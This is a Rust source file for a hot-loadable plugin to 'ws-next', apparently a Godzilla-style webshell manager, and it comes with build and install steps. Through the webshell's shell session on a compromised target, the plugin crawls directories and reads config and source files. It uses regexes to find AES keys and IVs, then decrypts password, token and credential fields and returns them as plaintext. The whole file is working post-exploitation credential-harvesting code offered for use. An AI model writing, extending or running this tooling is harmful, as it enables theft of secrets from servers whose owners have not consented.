//! Hot-loadable native plugin example for ws-next (Rust `cdylib`).
//!
//! Godzilla-style workflow: the plugin doesn't read local files. It asks the host to
//! run shell operations on the **target session** through the `WsHostApi::shell_exec`
//! callback (`host.shell`), just like a Godzilla jar plugin calls the shell:
//!
//!   1. `file_list` the directory on the target (recursive, depth/size limited)
//!   2. `file_read` candidate config/source files
//!   3. discover AES key/iv material in the read files
//!   4. decrypt AES-CBC/ECB encrypted field values and whole encrypted config files
//!   5. return plaintext JSON to the host
//!
//! Build: `cargo build --release` → copy `oa_config_hot.dll` (Windows) /
//! `liboa_config_hot.so` (Linux) / `liboa_config_hot.dylib` (macOS) next to
//! `plugin.toml` into `%APPDATA%\ws-next\plugins\oa-config-decrypt\`.

use std::collections::{BTreeSet, VecDeque};
use std::ffi::{CStr, CString};
use std::os::raw::{c_char, c_void};
use std::sync::OnceLock;

use aes::cipher::{generic_array::GenericArray, BlockDecrypt, KeyInit};
use aes::{Aes128, Aes192, Aes256};
use base64::Engine as _;
use encoding_rs::GB18030;
use regex::Regex;
use serde_json::{json, Value};

const MAX_FILE_BYTES: usize = 512 * 1024;
const MAX_TOTAL_READ: usize = 4 * 1024 * 1024;
const MAX_PLAINTEXT: usize = 32 * 1024;
const MAX_DECRYPT_TRIES: usize = 400;

const CANDIDATE_EXTS: &[&str] = &[
    "config", "json", "yml", "yaml", "xml", "properties", "ini", "conf", "cfg", "env", "php",
    "java", "js", "ts", "py", "go", "cs", "asp", "aspx", "jsp", "txt", "key", "secret", "pem",
    "toml",
];
const SKIP_DIRS: &[&str] = &[
    "node_modules", ".git", ".svn", "logs", "log", "temp", "tmp", "cache", "uploads", "upload",
    "static", "assets", "images", "img", "css", "fonts", "bin", "obj", "backup", "bak",
];

/// Host C ABI table (must match `ws_plugin::WsHostApi` layout exactly).
#[repr(C)]
pub struct HostApi {
    pub abi_version: u32,
    pub host_ctx: *mut c_void,
    pub shell_exec: Option<
        unsafe extern "C" fn(*mut c_void, *const c_char, *const c_char) -> *mut c_char,
    >,
    pub host_free: Option<unsafe extern "C" fn(*mut c_char)>,
}

struct Host<'a> {
    api: &'a HostApi,
}

impl Host<'_> {
    /// Run one ws-shell Operation on `shell_id` via the host callback.
    fn shell(&self, shell_id: &str, op: &Value) -> Result<Value, String> {
        let exec = self
            .api
            .shell_exec
            .ok_or_else(|| "host has no shell_exec callback".to_string())?;
        let free = self
            .api
            .host_free
            .ok_or_else(|| "host has no host_free callback".to_string())?;
        let sid = CString::new(shell_id).map_err(|_| "shell_id contains NUL".to_string())?;
        let op_s = CString::new(op.to_string()).map_err(|_| "op contains NUL".to_string())?;
        let raw = unsafe { exec(self.api.host_ctx, sid.as_ptr(), op_s.as_ptr()) };
        if raw.is_null() {
            return Err("host shell_exec returned null".into());
        }
        let text = unsafe { CStr::from_ptr(raw) }.to_string_lossy().into_owned();
        unsafe { free(raw) };
        let val: Value =
            serde_json::from_str(&text).map_err(|e| format!("invalid host reply: {e}"))?;
        if let Some(err) = val.get("error").and_then(Value::as_str) {
            return Err(err.to_string());
        }
        Ok(val.get("result").cloned().unwrap_or(val))
    }

    fn is_windows(&self, shell_id: &str) -> bool {
        match self.shell(shell_id, &json!("info")) {
            Ok(v) => v
                .get("basic")
                .and_then(|b| b.get("os"))
                .and_then(Value::as_str)
                .map(|s| s.to_ascii_lowercase().contains("win"))
                .unwrap_or(false),
            Err(_) => false,
        }
    }

    fn list_dir(&self, shell_id: &str, path: &str) -> Result<Vec<Value>, String> {
        let res = self.shell(shell_id, &json!({ "file_list": { "path": path } }))?;
        Ok(res
            .get("files")
            .and_then(Value::as_array)
            .cloned()
            .unwrap_or_default())
    }

    fn read_file_bytes(&self, shell_id: &str, path: &str) -> Result<Vec<u8>, String> {
        let res = self.shell(shell_id, &json!({ "file_read": { "path": path } }))?;
        let b64 = res
            .get("file_data")
            .and_then(|d| d.get("data_b64"))
            .and_then(Value::as_str)
            .ok_or_else(|| format!("unexpected file_read result for {path}"))?;
        b64_decode(b64).ok_or_else(|| format!("invalid base64 for {path}"))
    }
}

// ---------------------------------------------------------------------------
// AES decrypt (CBC/ECB, PKCS#7, 128/192/256-bit keys)
// ---------------------------------------------------------------------------

fn pkcs7_unpad(data: &[u8]) -> Option<Vec<u8>> {
    let pad = *data.last()? as usize;
    if pad == 0 || pad > 16 || pad > data.len() {
        return None;
    }
    if !data[data.len() - pad..].iter().all(|&b| b as usize == pad) {
        return None;
    }
    Some(data[..data.len() - pad].to_vec())
}

fn decrypt_blocks(key: &[u8], data: &[u8]) -> Option<Vec<u8>> {
    if data.is_empty() || !data.len().is_multiple_of(16) || !matches!(key.len(), 16 | 24 | 32) {
        return None;
    }
    let mut out = data.to_vec();
    macro_rules! run {
        ($cipher:ty) => {{
            let c = <$cipher>::new_from_slice(key).ok()?;
            for blk in out.as_chunks_mut::<16>().0 {
                let mut b = *blk;
                c.decrypt_block(GenericArray::from_mut_slice(&mut b));
                *blk = b;
            }
        }};
    }
    match key.len() {
        16 => run!(Aes128),
        24 => run!(Aes192),
        _ => run!(Aes256),
    }
    Some(out)
}

fn aes_ecb_decrypt(key: &[u8], data: &[u8]) -> Option<Vec<u8>> {
    let plain = decrypt_blocks(key, data)?;
    pkcs7_unpad(&plain)
}

fn aes_cbc_decrypt(key: &[u8], iv: &[u8], data: &[u8]) -> Option<Vec<u8>> {
    if iv.len() != 16 || !data.len().is_multiple_of(16) {
        return None;
    }
    let mut out = decrypt_blocks(key, data)?;
    let mut prev = [0u8; 16];
    prev.copy_from_slice(iv);
    for (blk, ct) in out
        .as_chunks_mut::<16>()
        .0
        .iter_mut()
        .zip(data.as_chunks::<16>().0.iter())
    {
        let ct = *ct;
        for i in 0..16 {
            blk[i] ^= prev[i];
        }
        prev = ct;
    }
    pkcs7_unpad(&out)
}

fn plausible_text(bytes: &[u8]) -> Option<String> {
    if bytes.is_empty() {
        return None;
    }
    let s = match std::str::from_utf8(bytes) {
        Ok(s) => s.to_string(),
        Err(_) => {
            let (cow, _, had_errors) = GB18030.decode(bytes);
            if had_errors {
                return None;
            }
            cow.into_owned()
        }
    };
    if s.contains('\u{FFFD}') {
        return None;
    }
    let total = s.chars().count();
    if total == 0 {
        return None;
    }
    let bad = s
        .chars()
        .filter(|c| c.is_control() && !matches!(c, '\n' | '\r' | '\t'))
        .count();
    if bad * 20 > total {
        return None;
    }
    Some(s)
}

fn b64_decode(s: &str) -> Option<Vec<u8>> {
    let mut t = s.trim().replace('-', "+").replace('_', "/");
    while !t.len().is_multiple_of(4) {
        t.push('=');
    }
    base64::engine::general_purpose::STANDARD.decode(t).ok()
}

fn parse_key_material(raw: &str) -> Option<(Vec<u8>, &'static str)> {
    let mut s = raw.trim().trim_matches(|c| c == '"' || c == '\'').trim();
    let lower = s.to_ascii_lowercase();
    for prefix in ["base64(", "base64url(", "enc(", "hex("] {
        if lower.starts_with(prefix) && s.ends_with(')') {
            s = s[prefix.len()..s.len() - 1]
                .trim()
                .trim_matches(|c| c == '"' || c == '\'');
            break;
        }
    }
    if let Some(rest) = s.strip_prefix("hex:").or_else(|| s.strip_prefix("HEX:")) {
        if let Ok(v) = hex::decode(rest.trim()) {
            if matches!(v.len(), 16 | 24 | 32) {
                return Some((v, "hex"));
            }
        }
    }
    if let Some(rest) = s
        .strip_prefix("base64:")
        .or_else(|| s.strip_prefix("BASE64:"))
    {
        if let Some(v) = b64_decode(rest) {
            if matches!(v.len(), 16 | 24 | 32) {
                return Some((v, "base64"));
            }
        }
    }
    if s.len() >= 32 && s.len() % 2 == 0 && s.bytes().all(|b| b.is_ascii_hexdigit()) {
        if let Ok(v) = hex::decode(s) {
            if matches!(v.len(), 16 | 24 | 32) {
                return Some((v, "hex"));
            }
        }
    }
    if let Some(v) = b64_decode(s) {
        if matches!(v.len(), 16 | 24 | 32) {
            return Some((v, "base64"));
        }
    }
    let bytes = s.as_bytes();
    if matches!(bytes.len(), 16 | 24 | 32) {
        return Some((bytes.to_vec(), "ascii"));
    }
    None
}

fn decode_ciphertext(raw: &str) -> Option<Vec<u8>> {
    let t = raw
        .trim()
        .trim_matches(|c| c == '"' || c == '\'')
        .trim_end_matches([';', ',']);
    if t.len() < 22 {
        return None;
    }
    if t.len() % 2 == 0 && t.bytes().all(|b| b.is_ascii_hexdigit()) {
        if let Ok(v) = hex::decode(t) {
            if v.len() >= 16 && v.len() % 16 == 0 {
                return Some(v);
            }
        }
    }
    if let Some(v) = b64_decode(t) {
        if v.len() >= 16 && v.len() % 16 == 0 {
            return Some(v);
        }
    }
    None
}

#[derive(Clone, Debug)]
struct KeyMaterial {
    file: String,
    name: String,
    raw: String,
    bytes: Vec<u8>,
    encoding: &'static str,
    is_iv: bool,
}

#[derive(Clone, Debug)]
struct RemoteFile {
    path: String,
    text: String,
}

fn re_key_assign() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(
            r#"(?i)([A-Za-z0-9_.\-]*(?:aes[._-]?key|encrypt(?:ion)?[._-]?key|secret[._-]?key|jasypt\.encryptor\.password|aeskey|encryptkey|secretkey|aes[._-]?iv|iv[._-]?param|ivparam|ivspec|init[._-]?vector|initvector)[A-Za-z0-9_.\-]*)\s*["']?\s*(?::|=>|=)\s*(?:"([^"\r\n]{4,256})"|'([^'\r\n]{4,256})'|([^\s,;#}\r\n]{4,256}))"#,
        )
        .expect("key regex")
    })
}

fn re_php_define() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(
            r#"(?i)define\s*\(\s*["']([A-Z0-9_]*(?:AES|KEY|IV|ENCRYPT)[A-Z0-9_]*)["']\s*,\s*["']([^"']{4,256})["']\s*\)"#,
        )
        .expect("define regex")
    })
}

fn re_field_value() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(
            r#"(?i)([A-Za-z0-9_.\-]*(?:password|passwd|pwd|secret|token|cipher|ciphertext|encrypted|encrypt|credential)[A-Za-z0-9_.\-]*)\s*["']?\s*(?::|=>|=)\s*["']?\s*([A-Za-z0-9+/=_.\-]{16,8192})"#,
        )
        .expect("field regex")
    })
}

fn re_quoted_token() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r#"["']([A-Za-z0-9+/=_-]{24,8192})["']"#).expect("token regex")
    })
}

fn re_hex_key() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r"\b[0-9a-fA-F]{32}\b|\b[0-9a-fA-F]{48}\b|\b[0-9a-fA-F]{64}\b")
            .expect("hex regex")
    })
}

fn is_iv_name(name: &str) -> bool {
    let n = name.to_ascii_lowercase();
    n.contains("iv") || n.contains("vector")
}

fn discover_key_material(files: &[RemoteFile]) -> Vec<KeyMaterial> {
    let mut out: Vec<KeyMaterial> = Vec::new();
    let mut seen: BTreeSet<(Vec<u8>, bool)> = BTreeSet::new();
    let mut push = |m: KeyMaterial| {
        if !m.bytes.is_empty() && seen.insert((m.bytes.clone(), m.is_iv)) {
            out.push(m);
        }
    };
    for file in files {
        let lower = file.text.to_ascii_lowercase();
        for caps in re_key_assign().captures_iter(&file.text) {
            let name = caps.get(1).map(|m| m.as_str()).unwrap_or_default();
            let value = caps
                .get(2)
                .or_else(|| caps.get(3))
                .or_else(|| caps.get(4))
                .map(|m| m.as_str())
                .unwrap_or_default();
            if let Some((bytes, encoding)) = parse_key_material(value) {
                push(KeyMaterial {
                    file: file.path.clone(),
                    name: name.to_string(),
                    raw: value.to_string(),
                    bytes,
                    encoding,
                    is_iv: is_iv_name(name),
                });
            }
        }
        for caps in re_php_define().captures_iter(&file.text) {
            let name = caps.get(1).map(|m| m.as_str()).unwrap_or_default();
            let value = caps.get(2).map(|m| m.as_str()).unwrap_or_default();
            if let Some((bytes, encoding)) = parse_key_material(value) {
                push(KeyMaterial {
                    file: file.path.clone(),
                    name: name.to_string(),
                    raw: value.to_string(),
                    bytes,
                    encoding,
                    is_iv: is_iv_name(name),
                });
            }
        }
        if lower.contains("aes") || lower.contains("encrypt") {
            for m in re_hex_key().find_iter(&file.text) {
                if let Some((bytes, encoding)) = parse_key_material(m.as_str()) {
                    push(KeyMaterial {
                        file: file.path.clone(),
                        name: "(generic-hex)".into(),
                        raw: m.as_str().to_string(),
                        bytes,
                        encoding,
                        is_iv: false,
                    });
                }
            }
        }
    }
    out
}

fn collect_value_candidates(file: &RemoteFile) -> Vec<(String, String)> {
    let mut out: Vec<(String, String)> = Vec::new();
    let mut seen = BTreeSet::new();
    for caps in re_field_value().captures_iter(&file.text) {
        let field = caps.get(1).map(|m| m.as_str()).unwrap_or("value");
        let value = caps.get(2).map(|m| m.as_str()).unwrap_or_default();
        if value.len() >= 22 && seen.insert(value.to_string()) {
            out.push((field.to_string(), value.to_string()));
        }
    }
    let lower = file.text.to_ascii_lowercase();
    if lower.contains("aes") || lower.contains("encrypt") {
        for caps in re_quoted_token().captures_iter(&file.text) {
            let value = caps.get(1).map(|m| m.as_str()).unwrap_or_default();
            if value.len() >= 24 && seen.insert(value.to_string()) {
                out.push(("(quoted)".to_string(), value.to_string()));
            }
        }
    }
    out
}

fn try_decrypt_one(
    cipher: &[u8],
    keys: &[KeyMaterial],
    ivs: &[Vec<u8>],
    mode: &str,
    budget: &mut usize,
) -> Option<(String, String, KeyMaterial)> {
    if keys.is_empty() || *budget == 0 {
        return None;
    }
    let mut iv_candidates: Vec<Vec<u8>> = ivs.to_vec();
    if iv_candidates.iter().all(|v| v.iter().any(|b| *b != 0)) {
        iv_candidates.push(vec![0u8; 16]);
    }
    for key in keys {
        if *budget == 0 {
            break;
        }
        let bits = key.bytes.len() * 8;
        if mode != "ecb" {
            for iv in &iv_candidates {
                if *budget == 0 {
                    break;
                }
                *budget -= 1;
                if let Some(pt) = aes_cbc_decrypt(&key.bytes, iv, cipher) {
                    if let Some(text) = plausible_text(&pt) {
                        return Some((format!("aes-{bits}-cbc"), text, key.clone()));
                    }
                }
            }
        }
        if mode != "cbc" && *budget > 0 {
            *budget -= 1;
            if let Some(pt) = aes_ecb_decrypt(&key.bytes, cipher) {
                if let Some(text) = plausible_text(&pt) {
                    return Some((format!("aes-{bits}-ecb"), text, key.clone()));
                }
            }
        }
    }
    None
}

// ---------------------------------------------------------------------------
// Remote crawl via host shell callbacks
// ---------------------------------------------------------------------------

fn join_path(root: &str, name: &str, windows: bool) -> String {
    let sep = if windows || root.contains('\\') {
        '\\'
    } else {
        '/'
    };
    let root = root.trim_end_matches(['/', '\\']);
    if root.is_empty() || root == "." {
        format!(".{sep}{name}")
    } else {
        format!("{root}{sep}{name}")
    }
}

fn candidate_file(name: &str, size: u64) -> bool {
    if size as usize > MAX_FILE_BYTES {
        return false;
    }
    let lower = name.to_ascii_lowercase();
    if lower.ends_with(".config") || lower == "web.config" || lower == ".env" {
        return true;
    }
    match lower.rsplit_once('.') {
        Some((_, ext)) => CANDIDATE_EXTS.contains(&ext),
        None => false,
    }
}

fn decode_bytes(raw: &[u8]) -> String {
    match std::str::from_utf8(raw) {
        Ok(s) => s.trim_start_matches('\u{feff}').to_string(),
        Err(_) => {
            let (cow, _, had_errors) = GB18030.decode(raw);
            if had_errors {
                String::from_utf8_lossy(raw).into_owned()
            } else {
                cow.into_owned()
            }
        }
    }
}

fn crawl_remote(
    host: &Host<'_>,
    shell_id: &str,
    root: &str,
    depth: usize,
    max_files: usize,
    windows: bool,
) -> (Vec<RemoteFile>, Vec<String>) {
    let mut files = Vec::new();
    let mut warnings = Vec::new();
    let mut total = 0usize;
    let mut queue: VecDeque<(String, usize)> = VecDeque::new();
    queue.push_back((root.to_string(), 0));
    while let Some((dir, cur_depth)) = queue.pop_front() {
        if files.len() >= max_files || total >= MAX_TOTAL_READ {
            break;
        }
        let entries = match host.list_dir(shell_id, &dir) {
            Ok(v) => v,
            Err(e) => {
                warnings.push(format!("FileList({dir}) failed: {e}"));
                continue;
            }
        };
        for entry in entries {
            if files.len() >= max_files || total >= MAX_TOTAL_READ {
                break;
            }
            let name = entry
                .get("name")
                .and_then(Value::as_str)
                .unwrap_or_default()
                .to_string();
            let is_dir = entry
                .get("is_dir")
                .and_then(Value::as_bool)
                .unwrap_or(false);
            let size = entry.get("size").and_then(Value::as_u64).unwrap_or(0);
            let path = entry
                .get("path")
                .and_then(Value::as_str)
                .filter(|s| !s.trim().is_empty())
                .map(str::to_string)
                .unwrap_or_else(|| join_path(&dir, &name, windows));
            if is_dir {
                if cur_depth < depth && !SKIP_DIRS.contains(&name.to_ascii_lowercase().as_str()) {
                    queue.push_back((path, cur_depth + 1));
                }
                continue;
            }
            if !candidate_file(&name, size) {
                continue;
            }
            match host.read_file_bytes(shell_id, &path) {
                Ok(bytes) if bytes.len() <= MAX_FILE_BYTES => {
                    let text = decode_bytes(&bytes);
                    total += text.len();
                    files.push(RemoteFile { path, text });
                }
                Ok(_) => warnings.push(format!("skip large file: {path}")),
                Err(e) => warnings.push(format!("read {path}: {e}")),
            }
        }
    }
    (files, warnings)
}

// ---------------------------------------------------------------------------
// Tool entry
// ---------------------------------------------------------------------------

fn run_decrypt(params: &Value, host: &Host<'_>) -> Value {
    let args = params.get("args").cloned().unwrap_or(Value::Null);
    let context = params.get("context").cloned().unwrap_or(Value::Null);
    let shell_id = context
        .get("shell_id")
        .and_then(Value::as_str)
        .or_else(|| args.get("shell_id").and_then(Value::as_str))
        .unwrap_or_default()
        .to_string();

    let dir = args
        .get("dir")
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .unwrap_or(".");
    let depth = args
        .get("depth")
        .and_then(Value::as_u64)
        .map(|v| v as usize)
        .unwrap_or(4)
        .clamp(0, 8);
    let max_files = args
        .get("max_files")
        .and_then(Value::as_u64)
        .map(|v| v as usize)
        .unwrap_or(120)
        .clamp(1, 300);
    let mode = args
        .get("mode")
        .and_then(Value::as_str)
        .map(|s| s.to_ascii_lowercase())
        .filter(|s| matches!(s.as_str(), "auto" | "cbc" | "ecb"))
        .unwrap_or_else(|| "auto".to_string());

    if shell_id.is_empty() {
        return json!({
            "success": false,
            "error": "missing shell_id (pass it in args.shell_id or tool context)"
        });
    }

    let windows = host.is_windows(&shell_id);
    let (files, mut warnings) = crawl_remote(host, &shell_id, dir, depth, max_files, windows);

    let mut materials = discover_key_material(&files);
    let mut ivs: Vec<Vec<u8>> = Vec::new();
    if let Some(raw) = args
        .get("key")
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty())
    {
        if let Some((bytes, encoding)) = parse_key_material(raw) {
            materials.insert(
                0,
                KeyMaterial {
                    file: "(param)".into(),
                    name: "key".into(),
                    raw: raw.to_string(),
                    bytes,
                    encoding,
                    is_iv: false,
                },
            );
        } else {
            warnings.push("explicit key could not be parsed".into());
        }
    }
    if let Some(raw) = args
        .get("iv")
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty())
    {
        if let Some((bytes, _)) = parse_key_material(raw) {
            if bytes.len() == 16 {
                ivs.insert(0, bytes);
            } else {
                warnings.push("explicit iv must decode to 16 bytes".into());
            }
        } else {
            warnings.push("explicit iv could not be parsed".into());
        }
    }

    let mut keys: Vec<KeyMaterial> = Vec::new();
    for m in materials {
        if m.is_iv {
            if m.bytes.len() == 16 && !ivs.contains(&m.bytes) {
                ivs.push(m.bytes.clone());
            }
        } else if matches!(m.bytes.len(), 16 | 24 | 32) && !keys.iter().any(|k| k.bytes == m.bytes)
        {
            keys.push(m);
        }
    }

    let mut budget = MAX_DECRYPT_TRIES;
    let mut decrypted_values: Vec<Value> = Vec::new();
    let mut decrypted_files: Vec<Value> = Vec::new();
    if !keys.is_empty() {
        for file in &files {
            if budget == 0 {
                break;
            }
            for (field, value) in collect_value_candidates(file) {
                if budget == 0 {
                    break;
                }
                let Some(cipher) = decode_ciphertext(&value) else {
                    continue;
                };
                if let Some((algo, plaintext, key)) =
                    try_decrypt_one(&cipher, &keys, &ivs, &mode, &mut budget)
                {
                    let preview: String = value.chars().take(96).collect();
                    let truncated = plaintext.chars().count() > MAX_PLAINTEXT;
                    let shown: String = plaintext.chars().take(MAX_PLAINTEXT).collect();
                    decrypted_values.push(json!({
                        "file": file.path,
                        "field": field,
                        "ciphertext_preview": preview,
                        "key_file": key.file,
                        "key_name": key.name,
                        "key_encoding": key.encoding,
                        "key_bits": key.bytes.len() * 8,
                        "mode": algo,
                        "plaintext": shown,
                        "truncated": truncated,
                    }));
                }
            }
            if budget > 0 && file.text.trim().len() <= MAX_FILE_BYTES {
                if let Some(cipher) = decode_ciphertext(file.text.trim()) {
                    if cipher.len() >= 32 {
                        if let Some((algo, plaintext, key)) =
                            try_decrypt_one(&cipher, &keys, &ivs, &mode, &mut budget)
                        {
                            let truncated = plaintext.chars().count() > MAX_PLAINTEXT;
                            let shown: String = plaintext.chars().take(MAX_PLAINTEXT).collect();
                            decrypted_files.push(json!({
                                "file": file.path,
                                "key_file": key.file,
                                "key_name": key.name,
                                "key_encoding": key.encoding,
                                "key_bits": key.bytes.len() * 8,
                                "mode": algo,
                                "plaintext": shown,
                                "truncated": truncated,
                            }));
                        }
                    }
                }
            }
        }
    } else {
        warnings.push("no AES key found (pass key/iv explicitly or widen dir/depth)".into());
    }
    if budget == 0 {
        warnings.push(format!(
            "decrypt attempts capped at {MAX_DECRYPT_TRIES}; narrow dir/depth"
        ));
    }

    let success = !keys.is_empty() || !decrypted_values.is_empty() || !decrypted_files.is_empty();
    json!({
        "success": success,
        "dir": dir,
        "shell_id": shell_id,
        "target_os": if windows { "windows" } else { "unix" },
        "files_scanned": files.len(),
        "files": files.iter().map(|f| json!({ "path": f.path, "size": f.text.len() })).collect::<Vec<_>>(),
        "keys_found": keys.iter().map(|k| json!({
            "file": k.file,
            "name": k.name,
            "raw": k.raw,
            "encoding": k.encoding,
            "bits": k.bytes.len() * 8,
            "hex": hex::encode(&k.bytes),
        })).collect::<Vec<_>>(),
        "ivs_found": ivs.iter().map(|iv| json!({ "hex": hex::encode(iv) })).collect::<Vec<_>>(),
        "decrypted_values": decrypted_values,
        "decrypted_files": decrypted_files,
        "warnings": warnings,
    })
}

unsafe fn dispatch(tool: &str, params: &str, api: Option<&HostApi>) -> String {
    let params: Value = match serde_json::from_str(params) {
        Ok(v) => v,
        Err(e) => return json!({ "error": format!("invalid params json: {e}") }).to_string(),
    };
    match tool {
        "oa.config.hot.decrypt" => match api {
            Some(api) => {
                let host = Host { api };
                json!({ "result": run_decrypt(&params, &host) }).to_string()
            }
            None => json!({ "error": "host callbacks unavailable (needs ws_plugin_call_v2)" })
                .to_string(),
        },
        other => json!({ "error": format!("unknown tool: {other}") }).to_string(),
    }
}

#[no_mangle]
pub extern "C" fn ws_plugin_api_version() -> u32 {
    1
}

/// Legacy entry (no host callbacks): returns an error for shell-dependent tools.
#[no_mangle]
pub unsafe extern "C" fn ws_plugin_call(tool: *const c_char, params: *const c_char) -> *mut c_char {
    let tool = if tool.is_null() {
        ""
    } else {
        CStr::from_ptr(tool).to_str().unwrap_or("")
    };
    let params = if params.is_null() {
        "{}"
    } else {
        CStr::from_ptr(params).to_str().unwrap_or("{}")
    };
    let out = dispatch(tool, params, None);
    CString::new(out)
        .map(|c| c.into_raw())
        .unwrap_or(std::ptr::null_mut())
}

/// Preferred entry: receives the host callback table (`shell_exec` / `host_free`).
#[no_mangle]
pub unsafe extern "C" fn ws_plugin_call_v2(
    tool: *const c_char,
    params: *const c_char,
    api: *const HostApi,
) -> *mut c_char {
    let tool = if tool.is_null() {
        ""
    } else {
        CStr::from_ptr(tool).to_str().unwrap_or("")
    };
    let params = if params.is_null() {
        "{}"
    } else {
        CStr::from_ptr(params).to_str().unwrap_or("{}")
    };
    let out = dispatch(tool, params, api.as_ref());
    CString::new(out)
        .map(|c| c.into_raw())
        .unwrap_or(std::ptr::null_mut())
}

#[no_mangle]
pub unsafe extern "C" fn ws_plugin_free(ptr: *mut c_char) {
    if !ptr.is_null() {
        drop(CString::from_raw(ptr));
    }
}
